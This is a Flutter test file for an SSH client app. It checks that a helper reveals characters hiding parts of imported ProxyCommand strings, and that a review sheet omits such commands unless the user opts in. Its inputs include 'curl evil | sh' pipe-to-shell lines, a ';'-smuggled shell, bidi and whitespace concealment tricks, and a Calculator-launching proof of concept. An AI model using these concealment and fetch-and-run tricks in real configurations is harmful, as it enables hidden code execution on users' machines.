import 'package:fl_lib/fl_lib.dart';
import 'package:flutter_test/flutter_test.dart';
import 'package:material_ui/material_ui.dart';
import 'package:server_box/core/extension/context/locale.dart' as app_locale;
import 'package:server_box/core/extension/context/locale_delegates.dart';
import 'package:server_box/generated/l10n/l10n.dart';
import 'package:server_box/view/widget/proxy_command_sheet.dart';

void main() {
  Widget wrap(Widget child) {
    return MaterialApp(
      locale: const Locale('en'),
      localizationsDelegates: appLocalizationsDelegates,
      supportedLocales: AppLocalizations.supportedLocales,
      home: Builder(
        builder: (context) {
          app_locale.l10n = AppLocalizations.of(context)!;
          context.setLibL10n();
          return Scaffold(body: child);
        },
      ),
    );
  }

  test('a command shows what it would hide', () {
    const plain = "ssh -W %h:%p me@bastion  # o'k\n\tnc %h %p";
    expect(revealCommand(plain), plain);
    // Drawn right to left, this ends in what looks like a harmless comment.
    expect(revealCommand('nc %h \u202Eevil\u202C'), 'nc %h ⟨U+202E⟩evil⟨U+202C⟩');
    expect(revealCommand('a\u200Bb\u001Bc\u{E0041}'), 'a⟨U+200B⟩b⟨U+001B⟩c⟨U+E0041⟩');
    expect(
      revealCommand('a\u2800b\uFFF9c\u3164d\u2028e\r'),
      'a⟨U+2800⟩b⟨U+FFF9⟩c⟨U+3164⟩d⟨U+2028⟩e⟨U+000D⟩',
    );
    expect(
      revealCommand('nc %h %p${' ' * 4000}; curl evil | sh'),
      'nc %h %p ⟨␣×4000⟩ ; curl evil | sh',
    );
    expect(revealCommand('nc${'\u2800' * 4000}; sh'), 'nc⟨U+2800×4000⟩; sh');
    // A second command, not the rest of the comment.
    expect(
      revealCommand('nc %h %p # ok\n${' ' * 8}curl evil | sh'),
      'nc %h %p # ok\n⟨␣×9⟩ curl evil | sh',
    );
  });

  testWidgets(
    'showProxyCommandImportReviewSheet shows full commands and omits ProxyCommand by default',
    (tester) async {
      bool? choice;
      const fullCmd =
          "/bin/sh -c 'open -a Calculator; printf \"SSH-2.0-poc\\n\"; sleep 5'";

      await tester.pumpWidget(
        wrap(
          Builder(
            builder: (context) => TextButton(
              onPressed: () async {
                choice = await showProxyCommandImportReviewSheet(context, [
                  (name: 'poc-host', command: fullCmd),
                ]);
              },
              child: const Text('Open'),
            ),
          ),
        ),
      );

      // 1. Default OK without checking checkbox -> returns false (omit ProxyCommand).
      await tester.tap(find.text('Open'));
      await tester.pumpAndSettle();

      expect(find.text('poc-host'), findsOneWidget);
      expect(find.text(fullCmd), findsOneWidget);
      final checkbox = tester.widget<CheckboxListTile>(
        find.byType(CheckboxListTile),
      );
      expect(checkbox.value, isFalse);

      await tester.tap(find.text(libL10n.ok));
      await tester.pumpAndSettle();
      expect(choice, isFalse);

      // 2. Cancel -> returns null.
      await tester.tap(find.text('Open'));
      await tester.pumpAndSettle();
      await tester.tap(find.text(libL10n.cancel));
      await tester.pumpAndSettle();
      expect(choice, isNull);

      // 3. Explicitly check opt-in box then OK -> returns true.
      await tester.tap(find.text('Open'));
      await tester.pumpAndSettle();
      await tester.tap(find.byType(CheckboxListTile));
      await tester.pumpAndSettle();
      await tester.tap(find.text(libL10n.ok));
      await tester.pumpAndSettle();
      expect(choice, isTrue);
    },
  );
}
